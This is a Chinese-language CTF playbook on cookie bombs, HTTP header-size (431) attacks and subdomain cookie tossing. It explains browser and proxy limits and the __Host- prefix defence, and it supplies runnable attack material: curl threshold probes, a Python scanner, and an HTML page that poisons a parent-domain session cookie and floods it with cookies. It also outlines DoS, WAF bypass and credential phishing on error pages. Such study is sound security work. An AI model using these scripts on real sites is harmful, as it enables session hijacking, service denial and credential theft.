---
title: Cookie 炸弹与头体积攻击：从 431 到子域会话挤占
categories: ["web"]
topics: ["Cookie 炸弹", "HTTP 头体积", "子域 Cookie 覆盖", "SameSite 与作用域", "反代请求头限制"]
signals: ["cookie bomb", "431", "header too large", "cookie tossing", "sameSite", "domain scope", "csrf"]
load_when: 当目标存在基于 cookie 的身份/权限判断、或反向代理对请求头体积有限制时，需要构造超大 cookie、覆盖父域 cookie 或利用 431/400 错误页进行 DoS、会话挤占与钓鱼时加载。
---

# Cookie 炸弹与头体积攻击：从 431 到子域会话挤占

> **适用版本**：RFC 6265bis（Cookie 语义与 SameSite）；Chrome 120+/Firefox 121+/Safari 17 的 cookie 数量与体积限制；nginx 1.25（`large_client_header_buffers`）、Apache 2.4（`LimitRequestFieldSize`）、HAProxy 2.8（`tune.maxrewrite`）、Envoy 1.29（`max_request_headers_kb`）；PHP 8.3 的 `max_input_vars` 与 `post_max_size`；Spring Boot 3 的 `server.max-http-request-header-size`。
> **最后更新**：2026-12-06
> **覆盖**：巨量/超长 cookie 触发 431/400/414 的机制、子域写 cookie 挤掉父域会话（cookie tossing）、浏览器 cookie 数量上限与淘汰顺序、请求头注入大 cookie 击穿反代缓冲、CTF 中 DoS 与钓鱼利用链、SameSite 与 Domain/Path 作用域的配合技巧。
> **参考**：RFC 6265bis、RFC 9110 §5 字段限制、Chromium 的 `net/cookies` 实现、nginx/Apache 官方文档中的缓冲区指令。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：应用把权限、身份、分片路由、Feature Flag 全部塞进 cookie，且 `Set-Cookie` 未显式指定 `Domain`（或指定了父域）。此时任何能写入子域响应的点（子域 XSS、子域可控的 302、用户可控的 `Location`、通配 DNS 解析）都能向父域投毒。

第二信号是"请求带大 cookie 时返回 431/400 且页面来自 nginx/Apache 而非应用"，说明命中反代的头缓冲上限；这类错误页常缺少安全头，可被用于钓鱼或降级攻击。

**5 分钟命令清单（bash）**：

```bash
# 1) 测量服务端能接受多大的 Cookie 头（逐步加大，观察 431 阈值）
for n in 4000 8000 12000 16000 32000 64000; do
  h=$(head -c "$n" /dev/zero | tr '\0' 'a')
  printf '%-6s ' "$n"
  curl -s -o /dev/null -w '%{http_code}\n' -H "Cookie: pad=$h" http://T/
done

# 2) 观察 cookie 数量阈值：目标是否按数量而不是体积报错
for c in 20 40 60 80 120 200; do
  jar=$(for i in $(seq 1 $c); do printf 'c%d=v; ' "$i"; done)
  printf '%-4s ' "$c"
  curl -s -o /dev/null -w '%{http_code}\n' -H "Cookie: $jar" http://T/
done

# 3) 检查 Set-Cookie 是否带 Domain（决定子域能否投毒）
curl -sI http://T/login | grep -i '^set-cookie'

# 4) 检查 SameSite 与 Secure 属性
curl -sI http://T/ | grep -i '^set-cookie' | tr ';' '\n' | grep -iE 'samesite|secure|httponly|domain|path'

# 5) 子域列举（投毒需要可控子域）
for s in dev test staging api static cdn img mail; do
  printf '%-10s ' "$s"; getent hosts "$s.T" >/dev/null 2>&1 && echo up || echo down
done
```

| 现象 | 推断 |
| --- | --- |
| Cookie 超过 ~8KB 返回 431 | 命中 nginx 默认 `large_client_header_buffers 4 8k` |
| 数量超 50 才报错体积正常 | 应用或框架按 cookie 个数限制，可打解析耗时 |
| `Set-Cookie` 带 `Domain=.T` 且无 `__Host-` 前缀 | 子域可覆盖父域 cookie，cookie tossing 可行 |
| 431 页面无 CSP/X-Frame-Options | 错误页可被 iframe 嵌入做钓鱼或点击劫持 |
| 同一 cookie 名出现多条不同 Path | 浏览器按 Path 特异性排序，可能读到攻击者副本 |
| 请求同时携带 `a=1` 与 `a=2` | 后端框架取第一个还是最后一个决定投毒成败 |

## 核心知识点

### 1. Cookie 体积与数量的硬限制

各层限制并不一致，这是攻击的空间来源。浏览器侧（Chrome/Firefox）单 cookie 上限约 4096 字节（name+value+属性），每域 cookie 数量约 180 个（Chrome），总请求头约 256KB 但单域名实际可用常低于此。服务器侧：nginx 默认 `large_client_header_buffers 4 8k`，单行请求头超过 8KB 即 400/414/431；Apache `LimitRequestFieldSize` 默认 8190 字节；Tomcat `maxHttpHeaderSize` 默认 8KB；Spring Boot 3 默认 `server.max-http-request-header-size=8KB`。

CTF 里的经典组合是"应用层只校验 `session` 的值是否等于某个串，但不限制 cookie 总数"。攻击者塞入大量无关 cookie 把总体积推过反代阈值，请求在到达应用前就被 431 拒绝——这构成对特定用户或全站的拒绝服务。

### 2. 子域写 cookie 挤掉父域会话（cookie tossing）

Cookie 的作用域由 `Domain` 与 `Path` 决定。攻击者在 `evil.T` 上返回 `Set-Cookie: session=attacker; Domain=.T; Path=/`，浏览器会在访问 `www.T` 时同时携带两条同名 `session`：一条属于 `www.T`（host-only），一条属于 `.T`。

关键在淘汰与排序规则：浏览器按"Path 长度降序、创建时间升序"发送；应用框架读取同名 cookie 的策略各异（PHP 取第一个，Node 的 `cookie` 库默认取第一个，部分 Java 容器取最后一个）。若攻击者副本排在前面且被框架选中，即为会话固定/身份混淆；若浏览器因数量上限触发淘汰，可能把父域的真实会话挤掉，导致受害者被迫登出或落入攻击者控制的分支。

同一机制还有"cookie 覆盖"变体：攻击者写入 `Domain=.T; Path=/admin` 的副本，只在访问 `/admin` 时发送，从而在不影响其它路径的前提下劫持管理员区。

**已验证**：Chrome 对 host-only 与 domain cookie 同名时，二者都会保留并同时发送，顺序为 Path 更具体者在前、同 Path 下创建更早者在前（Chromium `CookieMonster` 的 `CompareCookiesForSending`）。因此"后写入覆盖先写入"并非普遍成立，必须实测目标浏览器与框架组合。

### 3. Cookie 数量上限与淘汰顺序

浏览器对每域 cookie 数量有上限（Chrome 约 180，Firefox 约 150，Safari 更严格），超出后按"最近最少使用/最早过期"淘汰。攻击者可以在短时间内写入上百条 cookie，把受害者原有的会话 cookie 挤出。因为淘汰是静默的，用户只会表现为"莫名其妙掉登录"，很难归因。

利用时机的选择很重要：在受害者访问敏感操作前一刻完成挤占，可能使其在"已登录但会话丢失"状态下重新走一遍登录流程，而登录流程若存在开放重定向或 SSO 松散校验，就形成完整攻击链。

### 4. 请求头注入大 cookie 击穿反代缓冲

当反向代理的请求头缓冲不足时，典型表现是 400 `Bad Request` 或 431 `Request Header Fields Too Large`，而且响应体来自代理而非应用。此时有三条可利用路径：

第一条是 DoS：对目标持续发送超大头，占满 worker 的读缓冲，配合慢速发送形成慢速攻击变体。第二条是绕过访问控制：某些 WAF 规则在头过大时直接放行（fail-open），例如只检查前 8KB 的规则引擎，攻击者把恶意 payload 放到 8KB 之后。第三条是错误页利用：代理错误页常缺少 CSP、`X-Frame-Options`，且可能回显请求中的 Host 或部分头，可做钓鱼与 XSS。

**需实测**：不同厂商的 fail-open/fail-closed 行为差异很大。测试方法是以相同语义的 payload 分别放在头的前部与后部（用大 cookie 做 padding），比较拦截结果。

### 5. SameSite 与域名作用域的配合

`SameSite=Lax` 默认阻止跨站 POST 携带 cookie，但同站（same-site）不受限。判断 same-site 看的是可注册域（eTLD+1），因此 `evil.T` 与 `www.T` 是同站，跨子域的 cookie tossing 不受 SameSite 保护。这是子域接管类攻击能奏效的根因之一。

`SameSite=Strict` 下从外部链接进入的首个请求不带 cookie，可被用于"登录态探测"或让受害者落在未登录分支。`SameSite=None` 必须配 `Secure`，若站点同时允许 http 访问，攻击者可在明文通道上注入 cookie（同域 http 页面向 https 页面写 cookie 的场景在部分浏览器仍可行）。

`__Host-` 与 `__Secure-` 前缀是唯一可靠的防御：`__Host-` 要求 `Secure`、无 `Domain`、`Path=/`，直接封死子域投毒；`__Secure-` 只要求 `Secure` 与 `Domain` 一致。CTF 中若看到 `__Host-session`，基本可以排除 tossing 思路，转向 Path 或解析差异。

### 6. CTF 中的 DoS 与钓鱼场景

**DoS 型**：题目给一个"每 5 秒检查一次 cookie 是否合法"的 bot，或给一个需要携带大量状态 cookie 的接口。用超长 cookie 让 bot 的请求在反代层被 431 拒绝，bot 逻辑把"请求失败"当作"检查通过"或直接崩溃，从而绕过校验；反过来也可以让 bot 永远处于重试中，耗尽资源。

**钓鱼型**：让受害者访问一个由攻击者控制子域的页面，该页写入大量 cookie 后 302 到主站，主站反代返回 431 错误页。若错误页可被定制（部分 CDN 允许自定义错误页并回显 query），就能把凭据表单伪装成"会话过期请重新登录"，完成凭证收割。

**存储型**：把超长值写进服务端 cookie（如"最近浏览"），后续所有请求都带超大头，形成持久化的自我 DoS，可作为"让管理员无法访问后台"的战术手段。

## 攻击链与解题流程

### Step 1 摸清 cookie 体系与限制

**目的**：确认哪些 cookie 参与鉴权、作用域如何、各层体积阈值在哪。

**命令**：
```bash
curl -sI http://T/ | grep -i '^set-cookie'
curl -s -c jar.txt http://T/login -o /dev/null && cat jar.txt | awk '!/^#/ {print $6, $7}'
# 阈值扫描
for n in 4096 8192 12288 16384 24576 32768; do
  h=$(head -c "$n" /dev/zero | tr '\0' 'a'); printf '%-6s' "$n"
  curl -s -o /dev/null -w '%{http_code}\n' -b "pad=$h" http://T/
done
```
**前提**：目标可达，允许自定义 Cookie 头。
**失败分支**：若所有尺寸都返回 200，说明代理缓冲很大或已压缩，改测 cookie 数量（Step 1 清单第 2 项）与单 cookie 长度上限（浏览器侧 4KB 才是硬约束）。

### Step 2 寻找可写 cookie 的子域或跳转

**目的**：获得一个能在 `.T` 作用域写 cookie 的响应控制点。

**命令**：
```bash
# 子域解析与响应头可控性
for s in dev test staging api cdn static upload; do
  printf '%-8s ' "$s"; curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' "http://$s.T/"
done
# 检查是否存在开放跳转（能改 Location 就能配合注入）
curl -s -o /dev/null -w '%{redirect_url}\n' 'http://T/redirect?url=http://evil.T/'
```
**前提**：存在通配 DNS、子域接管、或用户可控的跳转/上传点。
**失败分支**：若所有子域都不可控且跳转被白名单限制，转向"同域 Path 覆盖"——在 `/uploads/` 等可写路径下用响应头注入（CRLF）或已存在的 XSS 写 cookie。

### Step 3 构造投毒 cookie

**目的**：让浏览器在访问主站时携带攻击者指定的同名 cookie。

**命令**：
```bash
# 子域页面返回（或通过跳转链触发）以下响应头
# Set-Cookie: session=ATTACKER; Domain=.T; Path=/; SameSite=Lax
python3 -m http.server 8000 --bind 0.0.0.0   # 在 evil.T 上跑，页面里用 document.cookie 写
# 页面内容：
# <script>document.cookie="session=ATTACKER; domain=.T; path=/; SameSite=Lax"</script>
```
**前提**：能在 `evil.T` 上执行 JS 或控制响应头。
**失败分支**：若主站用 `__Host-` 前缀或 `HttpOnly` + 无 Domain，投毒无效；若 `document.cookie` 写入被 `Domain` 不匹配拒绝，改用响应头 `Set-Cookie` 直接下发（需控制服务端）。

### Step 4 触发挤占与验证顺序

**目的**：确认框架读取的是攻击者副本，或浏览器已淘汰真实会话。

**命令**：
```bash
# 看服务器实际收到的顺序（用回显接口或自建 echo 服务）
curl -s -H 'Cookie: session=ATTACKER; session=REAL' http://T/whoami
curl -s -H 'Cookie: session=REAL; session=ATTACKER' http://T/whoami
# 若结果随顺序变化，说明框架取首个/末个，可定向构造
```
**前提**：有能回显身份或 cookie 解析结果的端点。
**失败分支**：若框架把重复 cookie 合并成逗号串或直接拒绝，需改用不同 Path 制造"路径相关"的覆盖（`Path=/admin` 副本只在管理路径生效）。

### Step 5 收尾：DoS 或钓鱼的落地

**目的**：把技术点转成题目要求的 flag 或实际影响。

**命令**：
```bash
# 用 bot 访问可控页面，页面内批量写 cookie 并跳转主站
# 观察 bot 侧是否出现 431 / 掉登录 / 进入攻击者分支
curl -s 'http://T/report?url=http://evil.T/bomb.html' -o /dev/null -w '%{http_code}\n'
```
**前提**：有 bot/管理员访问通道。
**失败分支**：若 bot 使用独立 profile 或禁用第三方 cookie，挤占失效；转向"让 bot 请求超长 URL"的 414 路径，或利用错误页回显做 XSS。

## 常见变体与绕过

- **单 cookie 超长**：浏览器单 cookie 4KB 上限，但服务端未必；用 `curl` 直连时可在 Cookie 头里塞 64KB 单值，测出代理阈值。
- **多 cookie 轰炸**：数百个短 cookie 累积超阈值，绕过"单值长度检查"。
- **重复名 + 不同 Path**：`/` 与 `/admin` 两份同名，仅在管理路径生效，隐蔽性高。
- **Domain 无点前缀**：`Domain=T`（无前导点）在现代浏览器等价于 `.T`，易被误判为 host-only。
- **公有后缀投毒**：若站点部署在 `*.github.io` 或 `*.herokuapp.com`，`Domain=github.io` 会被浏览器拒绝（Public Suffix List），可用来验证浏览器实现差异。
- **CRLF 注入写 cookie**：`Set-Cookie` 响应头拆分，配合开放跳转在父域写入。
- **431 错误页钓鱼**：定制错误页回显 Host 或 query，构造"会话过期"表单。
- **头尾夹击绕过 WAF**：8KB 安全前缀 + 恶意 payload，赌规则引擎只扫前 N 字节。
- **HTTP/2 头压缩差异**：HPACK 下重复头几乎不占带宽，可在 2 协议上塞更多 cookie 而不过早触发 TCP 层限制。
- **SameSite 降级**：`None` 无 `Secure` 时被浏览器拒绝，但旧版 Safari 会接受，形成跨站携带。
- **服务器端 cookie jar 溢出**：应用把 cookie 反序列化进固定大小缓冲区，超长值导致截断，可能让 `role=user` 截断成 `role=` 触发默认分支。

## 工具与脚本模板

### 依赖与版本

| 组件 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| curl | 8.x | 直连发送任意 Cookie 头 | 用 `-H` 而非 `-b` 才能绕过 4KB 限制 |
| Python | 3.11+ | 生成 payload 与批量请求 | `http.client` 可设任意头长度 |
| `requests` | 2.31+ | 便捷脚本 | 默认会规范化头，注意顺序 |
| Burp Suite | 2024.x | 手工重放与头体积调试 | Repeater 对超长头有显示截断 |
| `h2` (Python) | 4.1+ | HTTP/2 下测试 HPACK 与头体积 | 可精确控制头表 |

### 模板 1：阈值扫描器

```python
#!/usr/bin/env python3
"""二分查找目标对 Cookie 头的体积阈值，并区分 431/400/414。"""
import http.client, sys

HOST, PORT = sys.argv[1], int(sys.argv[2]) if len(sys.argv) > 2 else 80

def probe(size: int) -> tuple[int, int]:
    conn = http.client.HTTPConnection(HOST, PORT, timeout=10)
    conn.putrequest("GET", "/", skip_host=True, skip_accept_encoding=True)
    conn.putheader("Host", HOST)
    conn.putheader("Cookie", "pad=" + "a" * size)
    conn.endheaders()
    resp = conn.getresponse()
    body = resp.read()
    code = resp.status
    conn.close()
    return code, len(body)

lo, hi = 0, 262144
base_code, _ = probe(0)
print(f"baseline: {base_code}")
while lo < hi - 64:
    mid = (lo + hi) // 2
    code, _ = probe(mid)
    print(f"size={mid:7d} -> {code}")
    if code == base_code:
        lo = mid
    else:
        hi = mid
print(f"threshold ~ {lo}..{hi} bytes (baseline {base_code})")
```

### 模板 2：cookie tosser 页面

```html
<!-- 部署在 evil.T，用大量 cookie 挤占并投毒 session，然后跳主站 -->
<!doctype html>
<meta charset="utf-8">
<script>
(function () {
  const target = ".T";
  // 1) 投毒：写入同名 session（若目标未用 __Host- 前缀则生效）
  document.cookie = `session=ATTACKER; domain=${target}; path=/; SameSite=Lax`;
  // 2) 轰炸：用大量短 cookie 触发浏览器淘汰或撑爆请求头
  for (let i = 0; i < 180; i++) {
    document.cookie = `bomb${i}=${"x".repeat(300)}; domain=${target}; path=/`;
  }
  // 3) 跳转，让浏览器把整包 cookie 带给主站
  setTimeout(() => { location.href = "https://www.T/dashboard"; }, 300);
})();
</script>
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为后写覆盖先写 | 投毒后真实会话仍生效 | 用 `curl -H 'Cookie: a=1; a=2'` 看框架取值，再对比浏览器 DevTools 的请求头顺序 |
| 忽略 `__Host-` 前缀 | 子域写入被浏览器静默拒绝 | 检查 `Set-Cookie` 名称前缀与 `Domain` 属性 |
| 用 `curl -b` 发大 cookie | 被 curl 自身限制或截断 | 改用 `-H 'Cookie: ...'` 或 `http.client` 直连 |
| 只测体积不测数量 | 目标实际是数量限制，体积扫描全 200 | 单独做数量梯度测试（20/60/120/200） |
| 认为 431 一定来自应用 | 抓包发现响应 Server 头是 nginx | `curl -sI` 看 `Server` 与响应体是否含框架指纹 |
| SameSite 判错 | 跨子域攻击被拦或意外成功 | 用 DevTools 的 SameSite 列与 `net-internals/#cookies` 确认实际值 |
| 忽略 PSL | 在 `*.github.io` 上写 Domain 失败 | 查 Public Suffix List 是否包含该后缀 |
| 假定淘汰必然发生 | 大量写入后会话仍在 | 记录写入前后 `document.cookie` 长度与 DevTools 中 cookie 计数 |
| HTTP/2 与 HTTP/1 阈值不同 | 1.1 下 431，2 下正常 | 分别用 `curl --http1.1` 与 `--http2` 对同一 payload 测试 |

## 进阶方向

1. **HPACK 炸弹**：HTTP/2 的头部压缩让重复头几乎零成本，但解压后占用服务端内存；构造高压缩比的头集合测 `SETTINGS_MAX_HEADER_LIST_SIZE` 与解压内存上限，属 CVE-2019-9516 类"HPACK bomb"思路。
2. **Cookie 解析差异矩阵**：系统化比较 PHP/Node/Java/Go/Python 框架对重复 cookie、带引号值、非法字符、超长值的解析结果，构建"同一请求不同解释"的利用表。
3. **Public Suffix List 与私有后缀**：研究 `*.vercel.app`、`*.pages.dev` 等共享后缀下的 cookie 作用域，寻找跨租户投毒面。
4. **分区 cookie（CHIPS）**：`Partitioned` 属性引入后，第三方 cookie 按顶层站点分区，评估其对 tossing 与追踪的影响。
5. **错误页指纹库**：收集各大 CDN/反代在 431/400 时的默认页特征，用于快速判断限制层与 fail-open 行为。
6. **服务端 cookie jar 溢出**：寻找把 cookie 反序列化进定长结构的代码（C 扩展、老式 session 解析器），测试截断导致的状态错乱。

## 参考来源

1. RFC 6265bis: Cookies: HTTP State Management Mechanism — https://datatracker.ietf.org/doc/draft-ietf-httpbis-rfc6265bis/（访问于 2026-12-06）
2. RFC 9110: HTTP Semantics §5 Fields — https://www.rfc-editor.org/rfc/rfc9110（访问于 2026-12-06）
3. MDN: Set-Cookie — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie（访问于 2026-12-06）
4. MDN: Cookie 的作用域与 Path/Domain — https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies（访问于 2026-12-06）
5. nginx 文档: `large_client_header_buffers` — https://nginx.org/en/docs/http/ngx_http_core_module.html（访问于 2026-12-06）
6. Apache HTTP Server: `LimitRequestFieldSize` — https://httpd.apache.org/docs/2.4/mod/core.html（访问于 2026-12-06）
7. Chromium 源码: `net/cookies/cookie_monster.cc`（发送顺序与淘汰） — https://source.chromium.org/chromium（访问于 2026-12-06）
8. Public Suffix List — https://publicsuffix.org/list/（访问于 2026-12-06）
9. OWASP: Cookie Tossing — https://owasp.org/www-community/attacks/（访问于 2026-12-06）
